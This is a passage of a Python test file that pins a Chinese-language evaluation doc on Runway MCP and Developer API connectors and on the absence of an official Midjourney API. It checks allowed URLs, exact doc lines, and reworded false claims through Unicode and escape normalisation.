"""Runway/Midjourney connector templates: BYO account, no secrets.

Runway ships an official hosted MCP (OAuth, user's own credits) and a
developer API (user's own key). Midjourney has no public official API
and prohibits automation, so there is deliberately no Midjourney
template. These tests pin that boundary; they do not prove a real
public-beta user OAuth login, generation, or client load (UNKNOWN
until verified with a real account in Cursor / Claude Code).

Pinning style (wuse B4, reviews 6395042422 / 6395699493 /
6396133225): whole-doc structural positive pin. This doc is a
dated evaluation snapshot, so its non-empty lines must equal
EXPECTED_DOC_LINES exactly (verbatim duplicates of a legal line
may repeat; any appended, reworded, deleted or reordered line
fails, in any wording, with or without boundary tokens -- plain
synonyms like 同意/放行/不花钱/中继/合租/中文数字阈值 cannot
bypass a token table that no longer decides admission). A new
line, even a harmless one or a rewritten warning, is fail-closed
by design and must update EXPECTED_DOC_LINES in the same reviewed
PR. Pin identity uses conservative canonicalisation only (strip /
line endings); the aggressive scan normalisation below (decode ->
NFKC -> combining-mark strip -> format-char drop -> homoglyph
fold -> concept fold) is a separate defence-in-depth layer for
the boundary/blacklist/template/host scans and never decides pin
identity, so an exotic spelling of a legal line still fails the
pin. The false-claim blacklist runs with only verbatim legal
lines scrubbed out: no negation-window exemption.

Template scan (review 6397878550 B4-1..B4-5, 6400651598
B4-3-R/B4-5-R, 6408852994 B4-3-R1-R1/B4-5-R2-R1,
6409417382 B4-3-R1-R1-R1/B4-5-R2-R1-R1/R2): one
composed pipeline -- escape-family normalisation (percent /
HTML / full JSON escape family incl. whitespace escapes /
brace-escape / hex-escape / U-escape, every spelling folded
to its codepoint and classified separator-or-letter once by
_is_separator_char, separator escapes through every layer to
fixpoint, letter mentions literal in every spelling),
segment-structural cover for long targets (a match crossing
the id|journey seam out of a whole ordinary-word segment --
valid / pyramid / hybrid / braid journey -- or glued as
legal-segment + journey, is that word's tail, not a token;
junk-attached segments, segment-start matches and glued
literal midjourney still block, uniformly in every view),
category-driven wildcard compact (all L*/M*/non-ASCII N*,
Han-range exemption), wildcard budgets (mj zero, long targets
at most three) with separator-segment anchoring, split-stream
decode-inspect with re-padding and forgiving decode
(padding- and discarded-trailing-bit-tolerant, modelling the
consumer decoder, so non-canonical bWp blocks like bWo),
candidate plausibility by token shape (a candidate whose
groups are all ordinary-word-shaped -- alphabetic, vowel-
bearing, lower or Capitalised -- is English text, not an
encoding, so ends / journey end stay legal; the same rule
applies to content, filenames and decoded payloads) and
non-ASCII
payloads re-entering the pipeline, adjacent-component path
fold, symlinked-directory walk.
Registered bounded residuals: base64 nesting depth 4 (recursion
bound 3), base32, reversed spelling, no-identifier relay
content, four-or-more unknown-script letter substitutions
in the long target (wildcard budget), base64 split by an
interior = padding character (no standard decoder
reconstructs it), JS octal escapes (JSON consumers reject
them), and narrow legal overreach on mjolnir / a file named
m.json (tracked, not excepted).
"""
import base64
import binascii
import codecs
import html
import json
import os
import re
import unicodedata
import zlib
from pathlib import Path
from urllib.parse import unquote, urlparse

REPO = Path(__file__).resolve().parents[2]
DOC = REPO / "docs" / "runway-midjourney-connect.md"
TEMPLATES = REPO / "fleet-kit" / "templates"
MCP_TEMPLATE = TEMPLATES / "runway-mcp.json"
ENV_TEMPLATE = TEMPLATES / "runway-dev-api.env.example"
OFFICIAL_MCP_URL = "https://mcp.runwayml.com/mcp"

# The doc may link exactly these official URLs, nothing else: an
# added link, a spoofed host, a nonstandard port, userinfo, or an
# arbitrary path on an official host all change the set and fail.
OFFICIAL_DOC_URLS = {
    "https://mcp.runwayml.com/mcp",
    "https://api.dev.runwayml.com",
    "https://docs.dev.runwayml.com/",
    "https://runway.com/mcp",
    "https://help.runwayml.com/hc/en-us/articles/"
    "51931843164691-Connecting-to-Runway-MCP",
    "https://docs.midjourney.com/hc/en-us/articles/"
    "32013696484109-Community-Guidelines",
    "https://docs.midjourney.com/hc/en-us/articles/"
    "32083055291277-Terms-of-Service",
}
# Hosts named in the doc, with or without a scheme (dev.runwayml.com
# is mentioned bare). A scheme-less spoof host fails this set too.
OFFICIAL_DOC_HOSTS = {
    "mcp.runwayml.com",
    "dev.runwayml.com",
    "api.dev.runwayml.com",
    "docs.dev.runwayml.com",
    "runway.com",
    "help.runwayml.com",
    "docs.midjourney.com",
}

# Exact whole lines (stripped) carrying the guardrails and the
# Midjourney boundary. Rewording or negating any of them fails;
# adding a harmless line elsewhere does not.
EXACT_DOC_LINES = (
    "结论先行: Runway 可以做官方连接器, Midjourney 不能. 两家都不是",
    "就是 Claude Code `.mcp.json` 形状, 远程条目必须带",
    '`"type": "http"`, 只有 url 无 type 会被当 stdio 跳过.',
    "`claude mcp add --transport http runway https://mcp.runwayml.com/mcp`",
    '- Cursor: 远程条目用 url-only 形状 (与仓库既有',
    '`{"mcpServers": {"runway": {"url": "https://mcp.runwayml.com/mcp"}}}`',
    "- MCP 只走 Credits Mode: Pro/Max 的 Unlimited Mode 与 legacy",
    "Explore Mode 在 MCP 里都不适用, app 里免费的 upscale 等生成",
    "经 MCP 也收费. 想不花 credits 只能回 Runway app 用",
    "Unlimited Mode, 不要指望 MCP 免费.",
    "- 客户端审批设逐次确认: 生成前必须经用户逐次确认. 官方说明",
    "这类客户端要改成 Always ask (如 ChatGPT 的插件权限里选",
    "10 次生成; 单次估价超过当前余额 10%, 或累计估价达到用户",
    "2026-12-17 核查: Midjourney 没有公开官方 API, 没有 API key,",
    "自动化交互严格禁止, 违规账号可被封. 出处:",
    "按舰队规则不碰, 也不做逆向或浏览器自动化绕过. 不要用第三方",
    "Midjourney API 中转.",
    "- 用户本人手动在 Midjourney 网页/Discord 生成, 把图片文件发进",
)


# Boundary tokens: a doc line mentioning any of these is a
# boundary statement and must match ALLOWED_BOUNDARY_LINES
# verbatim (after normalization). Synonyms are included so the
# same claim in other words (第三方接口 / 非官方 API / 代理服务 /
# unofficial / 零 credits / no charge / skip confirmation) is
# still a boundary line and still has to be a legal one.
BOUNDARY_TOKEN_RE = re.compile(
    r"确认|审批|confirmation|confirm|skip|跳过|省略|非必需|逐次|"
    r"always\s*ask|allow\s*low-risk|credits?|unlimited|explore|免费|"
    r"收费|不扣|扣费|no\s*charge|midjourney|\bmj\b|第三方|"
    r"third[-\s]?party|非官方|unofficial|代理|中转|relay|proxy|"
    r"自动化|automation|脚本|saas|共享|代付|永久|过期|重试|上限|"
    r"余额|预算|阈值|\d+\s*(?:次|%|credits|小时)|api|接口|开放|"
    r"上线|\bkey\b|密钥|封号|合规|手动|绕过|approval|"
    r"without\s*asking|不经询问|不问|\bfree\b|oauth|\btype\b|"
    r"url-only|只填|stdio|"
    # Concept layer (review 6396133225): confirmation / free /
    # relay / BYO / threshold concepts, not just the original
    # token words. Admission no longer depends on this table
    # (whole-doc pin above); it is defence in depth.
    r"同意|批准|放行|许可|征得|首肯|点头|approve|\bask\b|"
    r"不花钱|花钱|点数|白嫖|蹭|不要钱|零成本|"
    r"中继|转接|拼车|合租|借道|搭车|商用|商业|报销|"
    r"长期有效|重发|估价|账户|套餐|生成|出图|绘图",
    re.IGNORECASE,
)

# Every boundary-carrying line of the doc, verbatim. Rewording,
# negating, or appending to one of these lines -- or adding any
# new boundary line -- fails; repeating a legal line verbatim
# (the only exemption) passes.
ALLOWED_BOUNDARY_LINES = frozenset((
    '# Runway / Midjourney 连接器评估 (2026-12-17 核查)',
    '结论先行: Runway 可以做官方连接器, Midjourney 不能. 两家都不是',
    'Octopus 成员, 只按工具连接器处理: Octopus 里的 agent 调用它生成',
    '## Runway: 官方 API + 官方托管 MCP, 公测用户自带账号',
    'Runway 有两条官方路线, 都按公测用户自带账号/密钥设计, 不以任何',
    '单个用户的账号额度为前提, Octopus 不代付, 不共享密钥:',
    'Streamable HTTP, 用户用自己的 Runway 账号 OAuth 登录授权, 无',
    'API key 进配置文件, 生成消耗该用户自己账号的 credits. 首次',
    '调用时由用户本人在浏览器完成授权. OAuth 授权范围含',
    '`api:read_write`: 授权即允许该客户端以你的账号读取并写入/',
    '生成, 只在你信任的客户端里授权, 不用时在 Runway 账号里撤销.',
    '`"type": "http"`, 只有 url 无 type 会被当 stdio 跳过.',
    '- Cursor: 远程条目用 url-only 形状 (与仓库既有',
    'URL 只填上面的官方地址.',
    '2. Developer API (备选): 开发者账号在 dev.runwayml.com 自行开通,',
    'API key 由用户自己保管, 只放 Hub 密钥库或 agent 运行环境变量',
    '`RUNWAYML_API_SECRET`, 绝不进聊天, 帖子, 仓库或 Octopus 成员',
    '档案. 占位模板见 `fleet-kit/templates/runway-dev-api.env.example`.',
    '请求 base URL 是 `https://api.dev.runwayml.com`, 每请求带',
    '`Authorization: Bearer <key>` 与',
    'Runway 连接器走 Developer API key, 密钥存设备安全存储, 供 app',
    '内连接状态与调用; 本文档的托管 MCP 是 agent 侧路线, OAuth 登录,',
    '不存 API key. 两条路消耗的 credits 口径不同 (Dev API 扣开发者',
    '项目余额, MCP 扣 Runway 账号 credits 且只走 Credits Mode),',
    '不要混用同一把 key, 也不要把 Dev API key 填进 MCP 配置.',
    'list_workspaces, show_plans_and_credits, generate_video,',
    'get_task 等. 生成是异步任务, 先 get_task 查状态再报成功.',
    '护栏 (credits 是用户自己的钱):',
    '- MCP 只走 Credits Mode: Pro/Max 的 Unlimited Mode 与 legacy',
    'Explore Mode 在 MCP 里都不适用, app 里免费的 upscale 等生成',
    '经 MCP 也收费. 想不花 credits 只能回 Runway app 用',
    'Unlimited Mode, 不要指望 MCP 免费.',
    '- 客户端审批设逐次确认: 生成前必须经用户逐次确认. 官方说明',
    '指出, 有的客户端默认 Allow low-risk 会不经询问就启动生成;',
    '这类客户端要改成 Always ask (如 ChatGPT 的插件权限里选',
    'Always ask), 并在对话里先交代 "Always ask me before you',
    '- 生成前先 show_plans_and_credits 核余额并报估价; 估价只是',
    '近似, 实际扣费以 Runway 账单为准. 每次生成含重试与重新',
    '生成都收费, 失败重试前先确认上一笔状态.',
    '- 次数/预算阈值 (示例, 用户可改小): 每个工作流默认最多',
    '10 次生成; 单次估价超过当前余额 10%, 或累计估价达到用户',
    '预设预算 (如 500 credits) 时, 停下经用户确认再继续.',
    '熔断防 agent 循环烧 credits.',
    '- 失败或超时不直接重发: 先 get_task / list_recent 确认没生成,',
    '再决定重试, 避免重复扣费.',
    '- 产物 URL 会过期 (官方口径 24-48 小时), 生成完立即下载落盘.',
    '- 模型与套餐可用性以 show_plans_and_credits 与套餐页为准,',
    '不猜套餐门槛, 不擅自换模型.',
    '未实测项 (UNKNOWN): 本模板未用公测用户账号做 OAuth 登录加真实',
    '生成全程验证, 也未在 Cursor / Claude Code 真机客户端逐一实测',
    '加载; 套餐是否含 MCP 以 Runway 官方定价页和用户账号',
    'show_plans_and_credits 结果为准.',
    '## Midjourney: 无公开官方 API, 不做连接器',
    '2026-12-17 核查: Midjourney 没有公开官方 API, 没有 API key,',
    '没有开发者文档; 官方 Community Guidelines 明说不提供 API,',
    '自动化交互严格禁止, 违规账号可被封. 出处:',
    'https://docs.midjourney.com/hc/en-us/articles/32013696484109-Community-Guidelines',
    'https://docs.midjourney.com/hc/en-us/articles/32083055291277-Terms-of-Service',
    '2025 年的 Enterprise API 只是意向征集, 无文档, 价格与上线时间.',
    '艺术用途, 明说 not for SaaS products, 不是公开 API/MCP 发布,',
    '市面上的 Midjourney API 都是第三方非官方自动化, 有封号风险,',
    '按舰队规则不碰, 也不做逆向或浏览器自动化绕过. 不要用第三方',
    'Midjourney API 中转.',
    '- 用户本人手动在 Midjourney 网页/Discord 生成, 把图片文件发进',
    'Octopus 任务, agent 继续加工. 这是唯一合规的 Midjourney 用法.',
    '- 需要程序化生图时走有官方 API/MCP 的服务, 例如上面的 Runway',
    'generate_image, 或其他已连接的官方生图 API.',
    '- 若 Midjourney 日后发布官方 API/MCP 文档, 再按本文件 Runway',
    '同款模式 (用户自带账号, OAuth 优先, credits 护栏) 接入.',
))

# Whole-doc pin: every non-empty doc line, verbatim, in order.
EXPECTED_DOC_LINES = (
    '# Runway / Midjourney 连接器评估 (2026-12-17 核查)',
    '结论先行: Runway 可以做官方连接器, Midjourney 不能. 两家都不是',
    'agent 本体 (没有可带入的用户历史会话与任务通道), 所以都不做',
    'Octopus 成员, 只按工具连接器处理: Octopus 里的 agent 调用它生成',
    '媒体, 身份与任务仍在 Octopus.',
    '## Runway: 官方 API + 官方托管 MCP, 公测用户自带账号',
    'Runway 有两条官方路线, 都按公测用户自带账号/密钥设计, 不以任何',
    '单个用户的账号额度为前提, Octopus 不代付, 不共享密钥:',
    '1. 托管 MCP (首选, agent 侧): `https://mcp.runwayml.com/mcp`,',
    'Streamable HTTP, 用户用自己的 Runway 账号 OAuth 登录授权, 无',
    'API key 进配置文件, 生成消耗该用户自己账号的 credits. 首次',
    '调用时由用户本人在浏览器完成授权. OAuth 授权范围含',
    '`api:read_write`: 授权即允许该客户端以你的账号读取并写入/',
    '生成, 只在你信任的客户端里授权, 不用时在 Runway 账号里撤销.',
    '分客户端加法 (不要把一种形状套到所有客户端):',
    '- Claude Code: 模板 `fleet-kit/templates/runway-mcp.json`',
    '就是 Claude Code `.mcp.json` 形状, 远程条目必须带',
    '`"type": "http"`, 只有 url 无 type 会被当 stdio 跳过.',
    '也可以用命令添加:',
    '`claude mcp add --transport http runway https://mcp.runwayml.com/mcp`',
    '- Cursor: 远程条目用 url-only 形状 (与仓库既有',
    '`fleet-kit/templates/cursor-mcp-remote.json` 同形状):',
    '`{"mcpServers": {"runway": {"url": "https://mcp.runwayml.com/mcp"}}}`',
    '- 其他 MCP 客户端: 按该客户端文档选 Streamable HTTP 传输,',
    'URL 只填上面的官方地址.',
    '2. Developer API (备选): 开发者账号在 dev.runwayml.com 自行开通,',
    'API key 由用户自己保管, 只放 Hub 密钥库或 agent 运行环境变量',
    '`RUNWAYML_API_SECRET`, 绝不进聊天, 帖子, 仓库或 Octopus 成员',
    '档案. 占位模板见 `fleet-kit/templates/runway-dev-api.env.example`.',
    '请求 base URL 是 `https://api.dev.runwayml.com`, 每请求带',
    '`Authorization: Bearer <key>` 与',
    '`X-Runway-Version: 2024-11-06` 两个头.',
    '官方文档: https://docs.dev.runwayml.com/ , MCP 产品页:',
    'https://runway.com/mcp , MCP 官方说明:',
    'https://help.runwayml.com/hc/en-us/articles/51931843164691-Connecting-to-Runway-MCP',
    '选型说明 (与并行 PR #313 的口径对齐): Octopus app 目录里的',
    'Runway 连接器走 Developer API key, 密钥存设备安全存储, 供 app',
    '内连接状态与调用; 本文档的托管 MCP 是 agent 侧路线, OAuth 登录,',
    '不存 API key. 两条路消耗的 credits 口径不同 (Dev API 扣开发者',
    '项目余额, MCP 扣 Runway 账号 credits 且只走 Credits Mode),',
    '不要混用同一把 key, 也不要把 Dev API key 填进 MCP 配置.',
    '工具面 (以连接后 list-tools 实时枚举为准, 不写死): whoami,',
    'list_workspaces, show_plans_and_credits, generate_video,',
    'generate_image, edit_video, upscale, generate_speech/music,',
    'get_task 等. 生成是异步任务, 先 get_task 查状态再报成功.',
    '护栏 (credits 是用户自己的钱):',
    '- MCP 只走 Credits Mode: Pro/Max 的 Unlimited Mode 与 legacy',
    'Explore Mode 在 MCP 里都不适用, app 里免费的 upscale 等生成',
    '经 MCP 也收费. 想不花 credits 只能回 Runway app 用',
    'Unlimited Mode, 不要指望 MCP 免费.',
    '- 客户端审批设逐次确认: 生成前必须经用户逐次确认. 官方说明',
    '指出, 有的客户端默认 Allow low-risk 会不经询问就启动生成;',
    '这类客户端要改成 Always ask (如 ChatGPT 的插件权限里选',
    'Always ask), 并在对话里先交代 "Always ask me before you',
    'start any generation with Runway".',
    '- 生成前先 show_plans_and_credits 核余额并报估价; 估价只是',
    '近似, 实际扣费以 Runway 账单为准. 每次生成含重试与重新',
    '生成都收费, 失败重试前先确认上一笔状态.',
    '- 次数/预算阈值 (示例, 用户可改小): 每个工作流默认最多',
    '10 次生成; 单次估价超过当前余额 10%, 或累计估价达到用户',
    '预设预算 (如 500 credits) 时, 停下经用户确认再继续.',
    '熔断防 agent 循环烧 credits.',
    '- 失败或超时不直接重发: 先 get_task / list_recent 确认没生成,',
    '再决定重试, 避免重复扣费.',
    '- 产物 URL 会过期 (官方口径 24-48 小时), 生成完立即下载落盘.',
    '- 模型与套餐可用性以 show_plans_and_credits 与套餐页为准,',
    '不猜套餐门槛, 不擅自换模型.',
    '未实测项 (UNKNOWN): 本模板未用公测用户账号做 OAuth 登录加真实',
    '生成全程验证, 也未在 Cursor / Claude Code 真机客户端逐一实测',
    '加载; 套餐是否含 MCP 以 Runway 官方定价页和用户账号',
    'show_plans_and_credits 结果为准.',
    '## Midjourney: 无公开官方 API, 不做连接器',
    '2026-12-17 核查: Midjourney 没有公开官方 API, 没有 API key,',
    '没有开发者文档; 官方 Community Guidelines 明说不提供 API,',
    '自动化交互严格禁止, 违规账号可被封. 出处:',
    'https://docs.midjourney.com/hc/en-us/articles/32013696484109-Community-Guidelines',
    '与 Terms of Service:',
    'https://docs.midjourney.com/hc/en-us/articles/32083055291277-Terms-of-Service',
    '2025 年的 Enterprise API 只是意向征集, 无文档, 价格与上线时间.',
    '2026-10-10 官方还开过限量 MCP 测试: 申请制, 只面向纯创意/',
    '艺术用途, 明说 not for SaaS products, 不是公开 API/MCP 发布,',
    '不推翻"不做连接器"结论; Octopus 不申请, 不冒充测试资格.',
    '市面上的 Midjourney API 都是第三方非官方自动化, 有封号风险,',
    '按舰队规则不碰, 也不做逆向或浏览器自动化绕过. 不要用第三方',
    'Midjourney API 中转.',
    '替代路径:',
    '- 用户本人手动在 Midjourney 网页/Discord 生成, 把图片文件发进',
    'Octopus 任务, agent 继续加工. 这是唯一合规的 Midjourney 用法.',
    '- 需要程序化生图时走有官方 API/MCP 的服务, 例如上面的 Runway',
    'generate_image, 或其他已连接的官方生图 API.',
    '- 若 Midjourney 日后发布官方 API/MCP 文档, 再按本文件 Runway',
    '同款模式 (用户自带账号, OAuth 优先, credits 护栏) 接入.',
)


# Cyrillic/Greek lookalikes that NFKC does not fold (Мidjourney,
# Greek mu \u03bcj / micro sign, omicron, iota, ...).
_CONFUSABLES = str.maketrans({
    "\u0430": "a", "\u0441": "c", "\u0435": "e", "\u043e": "o",
    "\u0440": "p", "\u0445": "x", "\u0443": "y", "\u043c": "m",
    "\u0458": "j", "\u0456": "i", "\u0410": "A", "\u0421": "C",
    "\u0415": "E", "\u041e": "O", "\u0420": "P", "\u0425": "X",
    "\u041c": "M", "\u0408": "J", "\u0406": "I", "\u03bf": "o",
    "\u03b1": "a", "\u03b5": "e", "\u03b9": "i", "\u03bc": "m",
    "\u00b5": "m", "\u039c": "M", "\u03bd": "v", "\u03c1": "p",
    "\u03c4": "t", "\u03c7": "x", "\u03ba": "k", "\u0391": "A",
    "\u0392": "B", "\u0395": "E", "\u0397": "H", "\u0399": "I",
    "\u039a": "K", "\u039d": "N", "\u039f": "O", "\u03a1": "P",
    "\u03a4": "T", "\u03a7": "X", "\u0396": "Z", "\u0432": "b",
    "\u043d": "h", "\u043a": "k", "\u0442": "t", "\u0455": "s",
    "\u0454": "e", "\u04bb": "h",
    # Unicode dot equivalents fold to "." for host scanning.
    "\u3002": ".", "\uff0e": ".", "\u2024": ".", "\uff61": ".",
})


_ESCAPED_BACKSLASH = "\ue000"
# One escape decoder for every spelling family (B4-3-R1-R1):
# \\u{...}, \\uXXXX, \\xHH, \\UXXXXXXXX and the one-letter
# family all fold to their codepoint here, in one place. No
# per-spelling or per-codepoint separator list exists anywhere
# below: whether a decoded character is a separator is decided
# once, by class, in _is_separator_char.
# Brace escapes take any digit count (B4-3-R1-R1-R1): a JS
# consumer reads \\u{0000006d} as m (leading zeros, value
# <= 0x10FFFF), so the spelling's digit length is not
# enumerated here either -- any count folds to its codepoint,
# and only the value bound keeps \\u{110000} literal.
_ESCAPE_RE = re.compile(
    r"\\\\|\\u\{([0-9a-fA-F]+)\}|\\u([0-9a-fA-F]{4})"
    r'|\\x([0-9a-fA-F]{2})|\\U([0-9a-fA-F]{8})'
    r'|\\(["\\/bfnrtv])'
)
# The one-letter escapes a JSON/JS consumer reads as
# whitespace/control characters (B4-3-R): without these, a
# template value split by a JSON whitespace escape kept its
# letters in the scan stream and split-base64 / m<esc>j forms
# leaked, while the \u000a spelling already blocked.
_JSON_ESCAPES = {
    "n": "\n", "t": "\t", "r": "\r", "b": "\b", "f": "\f",
    "v": "\v", "/": "/", '"': '"',
}
# The escape spelling that may follow an escaped backslash
# (the second layer): same families as _ESCAPE_RE, anchored.
_ESCAPE_SPELLING_RE = re.compile(
    r"u\{([0-9a-fA-F]+)\}|u([0-9a-fA-F]{4})"
    r"|x([0-9a-fA-F]{2})|U([0-9a-fA-F]{8})"
)


def _escape_codepoint(digits):
    """Codepoint of an escape spelling's hex digits, any
    digit count: leading zeros are stripped before the int
    parse, so a 20-digit (or longer) brace spelling folds
    exactly like its short form and an over-range value
    stays over-range instead of overflowing the parse."""
    stripped = digits.lstrip("0") or "0"
    if len(stripped) > 6:
        return 0x110000
    return int(stripped, 16)


def _is_separator_char(ch):
    """The single separator classification (B4-3-R1-R1): a
    decoded character that is not alphanumeric is a separator
    -- whitespace of every Unicode flavour (space, tab, LF,
    VT, FF, CR, NEL U+0085, NBSP, U+2003, U+2028, U+3000),
    punctuation, symbols, controls and format characters all
    split a token the same way, however they were spelled.
    An alphanumeric decoded character is letter/digit text."""
    return not ch.isalnum()


def _decode_escapes(text):
    r"""Decode the backslash escape family (\\u{...},
    \\uXXXX, \\xHH, \\UXXXXXXXX, the one-letter
    whitespace/control escapes and \\/ / \\" / \\v) so an
    escaped spelling scans as the character a JSON/JS/Python
    consumer would read. Consumer model, one rule for every
    spelling family and every layer (B4-3-R3, B4-3-R1-R1):
    the spelling after an escaped backslash is decoded to its
    codepoint generically and classified once by
    _is_separator_char -- a separator-producing escape decodes
    through every layer to fixpoint, so \\n, \\u{000a},
    \\u0020, \\x20, \\u0085, \\u00a0, \\u2028,
    \\u3000, \u005cn, %5cn, %255cn and &#92;n all reach the
    separator a second consumer layer would read, at layer 2
    and layer 3 alike, in content and filenames. A
    doubly-escaped letter-producing escape is literal text
    mentioning an escape and stays legal in every spelling
    (\\u006d\\u006a, \\u{6d}\\u{6a}, \\x6d\\x6a),
    protected by a placeholder restored by _normalize after
    the fixpoint loop; only the outermost letter escape
    decodes. Surrogate pairs join."""
    def repl(match):
        if match.group(0) == "\\\\":
            rest = text[match.end():]
            if rest[:1] in _JSON_ESCAPES or rest[:1] == "\\":
                # Escaped backslash feeding a one-letter
                # separator escape: emit one backslash and let
                # the fixpoint loop decode it on the next pass.
                return "\\"
            spelling = _ESCAPE_SPELLING_RE.match(rest)
            if spelling:
                code = _escape_codepoint(
                    next(g for g in spelling.groups() if g)
                )
                if code <= 0x10FFFF and _is_separator_char(
                    chr(code)
                ):
                    # Separator escape in any spelling (brace,
                    # x, U, space codepoint, Unicode space):
                    # same fixpoint treatment as \\n above.
                    return "\\"
            return _ESCAPED_BACKSLASH
        if match.group(5):
            return _JSON_ESCAPES[match.group(5)]
        code = _escape_codepoint(
            next(g for g in match.groups()[:4] if g)
        )
        return chr(code) if code <= 0x10FFFF else match.group(0)

    decoded = _ESCAPE_RE.sub(repl, text)
    return re.sub(
        r"([\ud800-\udbff])([\udc00-\udfff])",
        lambda m: chr(
            0x10000
            + ((ord(m.group(1)) - 0xD800) << 10)
            + (ord(m.group(2)) - 0xDC00)
        ),
        decoded,
    )


def _normalize(text):
    """Unified scan-normalisation pipeline (fixed order).

    decode (HTML entities + percent + backslash escapes,
    bounded fixpoint, separator escapes through every layer;
    see _decode_escapes for the consumer model) -> NFKC ->
    NFD combining-mark strip (m + U+0301 scans as m) ->
    format/zero-width drop -> homoglyph fold. Every later
    view (compact, leet, rot13, decode-inspect) is taken over
    this normalised text, never over raw text: rot13 of raw
    text corrupts an escape (\n -> \a) before it can decode
    (B4-3-R1). Fullwidth,
    zero-width-split, homoglyph, Greek-mu and combining-mark
    spellings scan the same as the plain token. This aggressive
    view is for scans only; doc pin identity is conservative
    (see _assert_doc_pin).
    """
    folded = text
    for _ in range(8):
        decoded = _decode_escapes(unquote(html.unescape(folded)))
        if decoded == folded:
            break
        folded = decoded
    folded = folded.replace(_ESCAPED_BACKSLASH, "\\")
    folded = unicodedata.normalize("NFKC", folded)
    folded = unicodedata.normalize("NFD", folded)
    folded = "".join(
        ch for ch in folded
        if unicodedata.category(ch) not in ("Cf", "Mn", "Me")
    )
    folded = unicodedata.normalize("NFC", folded)
    return folded.translate(_CONFUSABLES)


_CN_DIGITS = str.maketrans("零一二三四五六七八九", "0123456789")


def _concept_view(text):
    """Concept fold on top of _normalize: Chinese numerals and
    percent/threshold words become digit forms (一千次 -> 1000次
    shape, 九成 -> 90% shape) so threshold concepts scan the
    same however they are written."""
    view = _normalize(text)
    view = re.sub(
        r"([零一二三四五六七八九])成",
        lambda m: m.group(1).translate(_CN_DIGITS) + "0%",
        view,
    )
    view = re.sub(
        r"([零一二三四五六七八九]+)(千|百|十)(次|%|credits)?",
        lambda m: (
            m.group(1).translate(_CN_DIGITS)
            + {"千": "000", "百": "00", "十": "0"}[m.group(2)]
            + (m.group(3) or "")
        ),
        view,
    )
    return view.translate(_CN_DIGITS)


def _read_doc():
    # Raw text: pin identity is conservative; scans normalise
    # their own view (see _assert_no_false_claims).
    return DOC.read_text(encoding="utf-8")


def _assert_boundary_lines(doc):
    for line in doc.splitlines():
        stripped = line.strip()
        if not stripped:
            continue
        # Concept view: synonyms + Chinese numerals; bare "mj"
        # glued to Han characters (MJ绘图) has no \b, so check
        # the compact form too.
        compact = re.sub(r"[^a-z0-9]", "", stripped.lower())
        if BOUNDARY_TOKEN_RE.search(_concept_view(stripped)) or (
            "mj" in compact or "midjourney" in compact
        ):
            assert stripped in ALLOWED_BOUNDARY_LINES, (
                f"boundary line not in verbatim allowlist: {stripped!r}"
            )

# Negation flips and contradicting claims, matched on the
# whitespace-stripped lowercased doc so spacing/case cannot hide
# them. Each pattern is narrow enough that the doc's own negated
# warnings (不要用第三方...中转, 都不适用, 不要指望 MCP 免费,
# 只有 url 无 type 会被当 stdio 跳过, Cursor url-only) stay legal.
FALSE_CLAIM_PATTERNS = (
    # R1: confirmation / Credits-only / no-API flips.
    r"(无需|无须|不必|不用|不需要|可跳过|跳过|免)[^。.;；]{0,16}(逐次确认|用户确认|确认|审批|alwaysask)",
    r"(不是|并非|不)只走",
    r"(不是|并非)仅走",
    r"(并非|不是)没有",
    r"(并非|不是)无公开",
    r"(?<!没)有公开官方",
    r"自动化[^。.;；]{0,8}(允许|不禁止|没问题|可以)",
    r"(unlimited|explore)(mode)?(也|同样|同样地)?(适用|可用|可以使用)",
    # R5: Claude Code shape contradiction (Cursor url-only is the
    # documented legal shape and is pinned by its exact line).
    r"(不需要|无需|无须|不用|不必)[^。.;；]{0,4}type",
    r"type[^。.;；]{0,6}(不需要|可选|可省略|非必填|不用填)",
    r"(只填|仅填|只需填|只要填|只写|仅写)url",
    r"claudecode[^。.;；]{0,24}(urlonly|只填|仅填|无需type|不需要type)",
    # R2: third-party relay blessing, either word order, zh + en.
    # The doc's own 不要用第三方 Midjourney API 中转 is excluded by
    # the negation window check in _assert_no_false_claims.
    r"(推荐|建议|使用|可用|可以用|可以走|走|接入|通过|经|用)[^。.;；]{0,16}(第三方|third-party|thirdparty)[^。.;；]{0,20}(中转|relay|mjapi|midjourneyapi)",
    r"(第三方|third-party|thirdparty)[^。.;；]{0,24}(中转|relay|mjapi|midjourneyapi)[^。.;；]{0,12}(可用|推荐|使用|接入|可以|没问题|好用)",
    r"(推荐|建议|使用|可用|可以用|走|接入)[^。.;；]{0,12}(中转|relay)(服务|api)?",
    r"(中转|relay)[^。.;；]{0,12}(可用|接入|推荐|使用|可以|没问题)",
    r"third-party[^。.;；]{0,30}relay",
    r"relay[^。.;；]{0,30}third-party",
    # R2: Unlimited/Explore free-through-MCP claims, either order,
    # with Mode/用户/经 insertions and English variants. Windows
    # stay below the distance in the doc's legal sentences
    # (Unlimited ... 都不适用, app 里免费; 不要指望 MCP 免费).
    r"(unlimited|explore)(mode)?(用户)?(经|在|通过|via)?mcp(里|中|上)?(也)?(免费|不扣|不收费|不花|free|nocredits)",
    r"mcp(里|中|上)?[^。.;；]{0,16}(unlimited|explore)(mode)?(用户)?[^。.;；]{0,10}(免费|不扣|不收费|不花|free|nocredits)",
    r"(unlimited|explore)(mode)?(用户)?[^。.;；]{0,12}(免费|不要钱|不扣credits|不收费|free|nocredits|withoutcredits)",
    r"(免费|不扣credits|不收费|free)[^。.;；]{0,12}(unlimited|explore)",
    r"unlimited[^。.;；]{0,24}(doesnotdeduct|doesn'tdeduct|notdeduct|withoutusingcredits)",
    # R1/R2 (review 6395699493): appended contradictions and
    # synonyms. The boundary-line allowlist already rejects any
    # new line carrying these tokens; these patterns also catch
    # a claim split across lines or glued onto a legal line.
    r"确认(环节|步骤)?(可以|可)?(省略|跳过|免除|非必需|不是必需|不需要|无需|不必|不用|可选)",
    r"(逐次)?(审批|确认)(非必需|不是必需|可省略|可以省略|可跳过)",
    r"(默认)?自动确认",
    r"skipconfirmation",
    r"noconfirmation(is)?(needed|required|necessary)",
    r"confirmation(is)?(optional|notrequired|notneeded|canbeskipped)",
    r"bypass(approval|confirmation)",
    r"without(asking|confirmation|approval)",
    r"noapproval(is)?(needed|required)",
    r"(unlimited|explore)[^。.;；]{0,20}(同样可用|也能用|也可以用|可用|适用|能用)",
    r"creditsmode(不是|并非|非)唯一",
    r"(零|免|no|zero)credits",
    r"nocharge",
    r"(midjourney|mj)(官方)?api(已)?(开放|上线|可用|发布)",
    r"官方api已(开放|上线)",
    r"(midjourney|mj)已(开放|上线)",
    r"脚本自动生成",
    r"自动生成(midjourney|mj)",
